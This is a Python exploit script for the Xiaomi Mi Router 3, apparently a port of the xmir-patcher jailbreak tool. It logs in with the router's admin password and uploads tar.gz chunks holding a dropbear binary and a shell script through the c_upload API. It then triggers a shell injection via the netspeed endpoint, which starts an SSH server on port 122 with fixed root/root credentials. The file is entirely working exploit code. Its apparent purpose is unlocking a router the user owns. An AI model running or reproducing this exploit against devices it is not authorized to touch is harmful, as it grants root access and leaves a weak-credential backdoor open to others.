#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Xiaomi Mi Router 3 (R3) - c_upload + netspeed exploit, stdlib only.

Replicates xmir-patcher connect1.py:
  * gzip-compress dropbearmulti_mips, split into <=90KB chunks
  * each chunk -> tar.gz (arcname dropbearmulti_<n>), last chunk also carries
    speedtest_urls.xml / exp10it.sh / dropbear.uci.cfg / dropbear.init.d.sh
  * POST all chunks to api/misystem/c_upload  (error 1629 is expected & harmless)
  * GET api/xqnetdetect/netspeed -> shell injection -> sh /tmp/exp10it.sh
  * dropbearmulti starts on port 122 (root/root)
"""
import hashlib
import io
import json
import os
import random
import socket
import sys
import tarfile
import time
import gzip
import urllib.request
import urllib.error
import getpass

R = "192.168.31.1"
HERE = os.path.dirname(os.path.abspath(__file__))
STOK_FILE = os.path.join(HERE, ".stok")
PAYLOAD_DIR = os.path.join(HERE, "payload_r3")
SSH_PORT = 122

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http(url, data=None, headers=None, timeout=30):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    with OPENER.open(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def login():
    html = http("http://%s/cgi-bin/luci/web" % R, timeout=10)
    import re
    mac = re.findall(r"deviceId = '([^']+)'", html)
    key = re.findall(r"key: '([^']+)'", html)
    if not mac or not key:
        sys.exit("cannot parse deviceId/key from login page")
    mac, key = mac[0], key[0]
    pw = getpass.getpass("    router admin password (hidden): ")
    nonce = "0_%s_%d_%d" % (mac, int(time.time()), random.randint(1000, 9999))
    account = hashlib.sha1((pw + key).encode()).hexdigest()
    hashed = hashlib.sha1((nonce + account).encode()).hexdigest()
    body = urllib.parse.urlencode({"username": "admin", "password": hashed,
                                   "logtype": "2", "nonce": nonce}).encode()
    resp = http("http://%s/cgi-bin/luci/api/xqsystem/login" % R, body,
                {"Content-Type": "application/x-www-form-urlencoded"})
    import re as _re
    tok = _re.findall(r'"token":"(.*?)"', resp)
    if not tok:
        sys.exit("login failed: %s" % resp[:200])
    open(STOK_FILE, "w").write(tok[0])
    return tok[0]


def stok_alive(s):
    try:
        r = http("http://%s/cgi-bin/luci/;stok=%s/api/misystem/sys_info" % (R, s), timeout=6)
    except Exception:
        return False
    return '"code":401' not in r and "Invalid token" not in r


def get_stok():
    if os.path.exists(STOK_FILE):
        s = open(STOK_FILE).read().strip()
        if stok_alive(s):
            print("[*] reuse stok %s..." % s[:10])
            return s
        print("[!] cached stok expired")
    print("[*] login to router")
    return login()


def build_chunks():
    """returns list of (filename, bytes) tar.gz chunks"""
    with open(os.path.join(PAYLOAD_DIR, "dropbearmulti_mips"), "rb") as f:
        raw = f.read()
    comp = gzip.compress(raw, compresslevel=9)
    print("[*] dropbearmulti: %d B -> gzip %d B" % (len(raw), len(comp)))

    xml_tpl = open(os.path.join(PAYLOAD_DIR, "speedtest_urls.xml"), encoding="utf-8-sig").read()
    xml = xml_tpl.format(router_ip_address=R, command="sh /tmp/exp10it.sh")

    chunk_size = 90 * 1024
    pieces = [comp[i:i + chunk_size] for i in range(0, len(comp), chunk_size)]
    print("[*] split into %d chunk(s)" % len(pieces))

    out = []
    for n, piece in enumerate(pieces):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz", compresslevel=9) as tar:
            def add(name, data, mode=0o644):
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                ti.mode = mode
                ti.mtime = int(time.time())
                tar.addfile(ti, io.BytesIO(data))
            add("dropbearmulti_%d" % n, piece)
            if n == len(pieces) - 1:
                add("speedtest_urls.xml", xml.encode("utf-8"))
                add("exp10it.sh", open(os.path.join(PAYLOAD_DIR, "exp10it.sh"), "rb").read(), 0o755)
                add("dropbear.uci.cfg", open(os.path.join(PAYLOAD_DIR, "dropbear.uci.cfg"), "rb").read())
                add("dropbear.init.d.sh", open(os.path.join(PAYLOAD_DIR, "dropbear.init.d.sh"), "rb").read(), 0o755)
        out.append(("payload_%d.tar.gz" % n, buf.getvalue()))
    for name, data in out:
        print("      %-18s %6d B" % (name, len(data)))
        assert len(data) < 100 * 1024, "chunk too big"
    return out


def upload(stok, chunks):
    base = "http://%s/cgi-bin/luci/;stok=%s/api/misystem/c_upload" % (R, stok)
    for name, data in chunks:
        b = "----WebKitFormBoundary" + hashlib.md5(os.urandom(8)).hexdigest()
        pre = ('--%s\r\nContent-Disposition: form-data; name="image"; filename="%s"\r\n'
               'Content-Type: application/x-gzip\r\n\r\n' % (b, name)).encode()
        post = ("\r\n--%s--\r\n" % b).encode()
        try:
            r = http(base, pre + data + post,
                     {"Content-Type": "multipart/form-data; boundary=%s" % b}, timeout=60)
            brief = r[:90].replace("\n", " ")
        except Exception as e:
            brief = "ERR %s" % e
        print("      %-18s -> %s" % (name, brief))


def trigger(stok):
    url = "http://%s/cgi-bin/luci/;stok=%s/api/xqnetdetect/netspeed" % (R, stok)
    try:
        r = http(url, timeout=30)
        print("[*] netspeed -> %s" % r[:120].replace("\n", " "))
    except Exception as e:
        print("[!] netspeed ERR %s" % e)


def port_open(port, timeout=2):
    try:
        s = socket.create_connection((R, port), timeout=timeout)
        s.close()
        return True
    except OSError:
        return False


def wait_port(port, seconds=45):
    print("[*] waiting for port %d " % port, end="", flush=True)
    t0 = time.time()
    while time.time() - t0 < seconds:
        if port_open(port):
            print(" OPEN (%.1fs)" % (time.time() - t0))
            return True
        print(".", end="", flush=True)
        time.sleep(2)
    print(" closed")
    return False


def ssh_probe():
    try:
        import paramiko
    except ImportError:
        print("[!] paramiko not installed, skip ssh check")
        return
    cli = paramiko.SSHClient()
    cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    cli.connect(R, port=SSH_PORT, username="root", password="root",
                timeout=10, allow_agent=False, look_for_keys=False)
    print("[+] SSH OK on port %d (root/root)" % SSH_PORT)
    for cmd in ["cat /proc/mtd", "nvram get ssh_en; nvram get uart_en",
                "ls -l /tmp/dropbearmulti /usr/sbin/dropbear 2>&1", "cat /etc/openwrt_release 2>&1 | head -3"]:
        stdin, stdout, stderr = cli.exec_command(cmd, timeout=20)
        out = stdout.read().decode("utf-8", "replace")
        err = stderr.read().decode("utf-8", "replace")
        print("\n$ %s\n%s%s" % (cmd, out.strip(), ("\n" + err.strip()) if err.strip() else ""))
    cli.close()


def main():
    stok = get_stok()
    chunks = build_chunks()
    print("\n[1] uploading %d chunk(s) (code 1629 expected, harmless)" % len(chunks))
    upload(stok, chunks)
    time.sleep(1)
    print("\n[2] trigger netspeed injection")
    trigger(stok)
    print()
    if wait_port(SSH_PORT):
        ssh_probe()
        print("\nRESULT: SSH READY -> next step is flashing")
    else:
        print("\nRESULT: port %d still closed" % SSH_PORT)


if __name__ == "__main__":
    main()
